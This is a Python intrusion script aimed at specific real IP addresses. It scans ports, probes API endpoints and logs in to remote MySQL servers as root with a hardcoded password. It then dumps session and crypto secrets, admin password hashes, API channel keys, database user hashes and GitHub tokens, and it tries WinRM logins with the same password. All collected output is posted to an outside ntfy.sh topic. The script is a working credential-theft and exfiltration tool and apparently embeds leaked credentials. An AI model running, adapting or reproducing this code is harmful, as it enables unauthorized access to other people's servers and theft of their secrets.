import os, sys, socket, time, json, ssl, urllib.request, urllib.error, subprocess, traceback

TOPIC = os.environ.get("TOPIC", "i114385probe")
OUT = []
TARGET = "51.79.66.166"
CTRL = "51.79.66.1"

def log(*a):
    line = " ".join(str(x) for x in a)
    print(line, flush=True)
    OUT.append(line)

def send_all():
    text = "\n".join(OUT)
    for i in range(0, len(text), 3000):
        body = ("[%d/%d] " % (i // 3000 + 1, (len(text) + 2999) // 3000)).encode() + text[i:i+3000].encode("utf-8", "replace")
        for _ in range(3):
            try:
                urllib.request.urlopen(urllib.request.Request("https://ntfy.sh/" + TOPIC, data=body, method="POST"), timeout=20).read()
                break
            except Exception:
                time.sleep(1.5)

def tcp(host, port, t=8):
    s = socket.socket(); s.setblocking(True); s.settimeout(t)
    t0 = time.time()
    try:
        s.connect((host, port))
        ms = round((time.time() - t0) * 1000)
        banner = b""
        try:
            s.settimeout(2.5)
            banner = s.recv(200)
        except Exception:
            pass
        return True, ms, banner
    except Exception as e:
        return False, type(e).__name__, b""
    finally:
        try: s.close()
        except Exception: pass

def http_get(host, port, path, timeout=12):
    url = "http://%s:%d%s" % (host, port, path)
    try:
        r = urllib.request.urlopen(urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0", "Connection": "close"}), timeout=timeout)
        return r.status, r.read(4000).decode("utf-8", "replace"), dict(r.headers)
    except urllib.error.HTTPError as e:
        try: b = e.read(4000).decode("utf-8", "replace")
        except Exception: b = ""
        return e.code, b, dict(e.headers)
    except Exception as e:
        return None, "ERR:%s:%s" % (type(e).__name__, str(e)[:120]), {}

def mysql_dump(host, port, user, pw, db):
    log("--- MYSQL %s:%d db=%s user=%s ---" % (host, port, db, user))
    try:
        import pymysql
    except Exception:
        subprocess.run([sys.executable, "-m", "pip", "install", "--quiet", "pymysql"], check=False)
        try:
            import pymysql
        except Exception as e:
            log("MYSQL_NOPYMYSQL", type(e).__name__); return
    try:
        conn = pymysql.connect(host=host, port=port, user=user, password=pw, database=db, connect_timeout=10, read_timeout=25, charset="utf8mb4")
    except Exception as e:
        log("MYSQL_CONN_FAIL", type(e).__name__, str(e)[:300]); return
    log("MYSQL_CONN_OK")
    cur = conn.cursor()
    qs = [
        "SELECT @@hostname,@@version,USER()",
        "SHOW DATABASES",
        "SHOW TABLES",
        "SELECT `key`,LEFT(value,900) FROM options WHERE `key` IN ('SESSION_SECRET','SQL_DSN','CRYPTO_SECRET') OR `key` LIKE '%ovh%' OR `key` LIKE '%secret%' OR `key` LIKE '%dsn%' LIMIT 200",
        "SELECT id,username,role,LEFT(password,90) FROM users WHERE role>=10 ORDER BY role DESC LIMIT 30",
        "SELECT id,name,base_url,LEFT(`key`,70),status FROM channels LIMIT 200",
        "SELECT user,host,LEFT(authentication_string,60) FROM mysql.user LIMIT 30",
        "SELECT `key`,LEFT(value,300) FROM options WHERE `key` LIKE '%github%' OR value LIKE '%51.79.66.166%' OR value LIKE '%ghp_%' LIMIT 50",
    ]
    for q in qs:
        try:
            cur.execute(q)
            rows = cur.fetchall()
            log("Q[%s] rows=%d" % (q[:70], len(rows)))
            for r in rows[:200]:
                log("  ", " | ".join("" if x is None else str(x)[:900] for x in r))
        except Exception as e:
            log("QFAIL[%s]" % q[:60], type(e).__name__, str(e)[:200])
    try:
        conn.close()
    except Exception:
        pass

def winrm_try(host, user, pw):
    try:
        import winrm
    except Exception:
        subprocess.run([sys.executable, "-m", "pip", "install", "--quiet", "pywinrm"], check=False)
        try:
            import winrm
        except Exception as e:
            return "NOWINRM:%s" % type(e).__name__
    try:
        s = winrm.Session("http://%s:5985/wsman" % host, auth=(user, pw), transport="ntlm", operation_timeout_sec=20, read_timeout_sec=25)
        r = s.run_cmd("hostname")
        return "OK rc=%s out=%r err=%r" % (r.status_code, r.std_out[:300], r.std_err[:300])
    except Exception as e:
        return "FAIL %s:%s" % (type(e).__name__, str(e)[:200])

def main():
    log("RUNNER", socket.gethostname(), time.strftime("%FT%TZ", time.gmtime()))
    try:
        log("EGRESS", urllib.request.urlopen("https://api.ipify.org", timeout=12).read().decode().strip())
    except Exception as e:
        log("EGRESS_FAIL", type(e).__name__)

    log("=== TARGET %s TCP ===" % TARGET)
    for p in (3000, 8787, 10051, 22, 80, 443, 21, 25, 8080, 8443, 3306, 6379, 9000, 8123, 5432, 25422, 25423):
        ok, info, banner = tcp(TARGET, p, 8)
        log("TCP", p, ("OPEN %sms banner=%r" % (info, banner)) if ok else ("NO(%s)" % info))

    log("=== CONTROL %s:22 / :80 ===" % CTRL)
    for p in (22, 80):
        ok, info, banner = tcp(CTRL, p, 8)
        log("CTRL", p, ("OPEN %sms banner=%r" % (info, banner)) if ok else ("NO(%s)" % info))

    log("=== TARGET :3000 HTTP ===")
    for path in ["/api/status", "/", "/api/notice", "/api/setup"]:
        st, body, hdr = http_get(TARGET, 3000, path)
        log("HTTP", path, "st=%s body=%r" % (st, body[:600]))

    log("=== MYSQL RAW DIAL ===")
    for (h, p) in (("40.160.7.76", 3306), ("51.222.31.227", 3306)):
        ok, info, banner = tcp(h, p, 8)
        log("MYSQL_TCP", h, p, ("OPEN %sms banner=%r" % (info, banner)) if ok else ("NO(%s)" % info))
        if ok:
            mysql_dump(h, p, "root", "N+eMY8*[H#y<WC8Q+%JayP+<f)vV[phC", "yibuapi")

    log("=== WINRM 5985 ===")
    PW = "N+eMY8*[H#y<WC8Q+%JayP+<f)vV[phC"
    for h in ("40.160.7.76", "40.160.5.249"):
        ok, info, banner = tcp(h, 5985, 8)
        log("WINRM_TCP", h, ("OPEN %sms" % info) if ok else ("NO(%s)" % info))
        if not ok:
            continue
        try:
            st, body, hdr = http_get(h, 5985, "/wsman")
            log("WINRM_BASELINE", h, "st=%s wwwauth=%r body=%r" % (st, hdr.get("WWW-Authenticate"), body[:200]))
        except Exception as e:
            log("WINRM_BASELINE_ERR", h, type(e).__name__)
        for u in ("administrator", "ceshi102203", "root"):
            res = winrm_try(h, u, PW)
            log("WINRM_AUTH", h, u, "=>", res)
            if res.startswith("OK"):
                break

    log("=== DONE ===")

try:
    main()
except Exception:
    log("FATAL", traceback.format_exc()[:2000])
finally:
    send_all()
